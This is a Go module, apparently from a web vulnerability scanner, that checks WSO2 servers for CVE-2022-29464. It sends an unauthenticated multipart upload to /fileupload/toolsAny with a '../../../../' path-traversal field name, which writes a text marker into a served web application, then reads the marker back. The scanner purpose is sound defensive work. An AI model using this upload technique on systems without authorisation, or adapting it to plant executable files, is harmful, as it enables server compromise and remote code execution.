package apps

import (
	"bytes"
	"context"
	"mime/multipart"
	"net/http"
	"net/textproto"
	"net/url"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(WSO2{}) }

const ruleWSO2Upload = "app.wso2.cve-2022-29464"

// wso2Webapp is the web application (in every affected product) the
// marker is written into, and served from.
const wso2Webapp = "authenticationendpoint"

// WSO2 checks WSO2's products (API Manager through 4.0.0, Identity Server
// through 5.11.0, and the others built on Carbon) for CVE-2022-29464: the
// file upload service (/fileupload/toolsAny) takes uploads without
// authentication and writes each where its form field's name leads, ../
// included, so anyone puts a JSP into a web application and runs code.
// Exploited widely (CISA KEV).
//
// On WSO2 (its Carbon console, or its pages), it uploads a random marker
// as ../../../../repository/deployment/server/webapps/authenticationendpoint/
// yw<random>.txt and asks /authenticationendpoint/yw<random>.txt: the
// marker served is the finding. The text file stays (it runs nothing), so
// it runs at --level intrusive. 7.0 requires authorization for the upload.
type WSO2 struct{}

func (WSO2) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.wso2",
		Name: "WSO2 file upload path traversal (CVE-2022-29464)",
		Description: "On WSO2, uploads a random marker through /fileupload/toolsAny into the authenticationendpoint web " +
			"application and reads it back: anyone writes files the server runs. The text file stays.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Intrusive,
		Tags:          []string{"apps", "wso2", "java", "rce", "upload"},
		Rules:         []string{ruleWSO2Upload},
	}
}

func (WSO2) Run(ctx context.Context, env *engine.Env) error {
	carbon, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/carbon/"}).String())
	wso2 := err == nil && strings.Contains(carbon.Response.Header.Get("Location"), "/carbon/admin/")
	for _, ex := range pages(env) {
		wso2 = wso2 || strings.Contains(string(ex.Body), "WSO2")
	}
	if !wso2 {
		return nil
	}
	name := "yw" + strings.ToLower(inject.Letters(10)) + ".txt"
	marker := "yawast-" + strings.ToLower(inject.Letters(16))
	field := "../../../../repository/deployment/server/webapps/" + wso2Webapp + "/" + name
	var body bytes.Buffer
	mw := multipart.NewWriter(&body)
	h := make(textproto.MIMEHeader)
	h.Set("Content-Disposition", `form-data; name="`+field+`"; filename="`+name+`"`)
	h.Set("Content-Type", "text/plain")
	part, err := mw.CreatePart(h)
	if err != nil {
		return nil
	}
	_, _ = part.Write([]byte(marker))
	_ = mw.Close()
	upload := env.Target.ResolveReference(&url.URL{Path: "/fileupload/toolsAny"}).String()
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, upload, &body)
	if err != nil {
		return nil
	}
	req.Header.Set("Content-Type", mw.FormDataContentType())
	up, err := env.HTTP.Do(req)
	if err != nil || up.Response.StatusCode != http.StatusOK {
		return nil
	}
	read := env.Target.ResolveReference(&url.URL{Path: "/" + wso2Webapp + "/" + name}).String()
	back, err := env.HTTP.Get(ctx, read)
	if err != nil || back.Response.StatusCode != http.StatusOK || !strings.Contains(string(back.Body), marker) {
		return nil
	}
	ev := back.Evidence()
	ev.Payload = `name="` + field + `"`
	ev.Highlight = marker
	ev.Related = append(ev.Related, up.Exchange("The upload, without credentials"))
	ev.Data = map[string]string{"file": "/" + wso2Webapp + "/" + name + " (left in place)",
		"shown": "a file uploaded without credentials, its field named " + field + ", was served back from the " +
			wso2Webapp + " web application"}
	env.Emit(finding.Finding{RuleID: ruleWSO2Upload, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: upload, Method: http.MethodPost, Parameter: "(field name)", ParameterIn: "body-multipart"},
		Evidence: ev})
	return nil
}
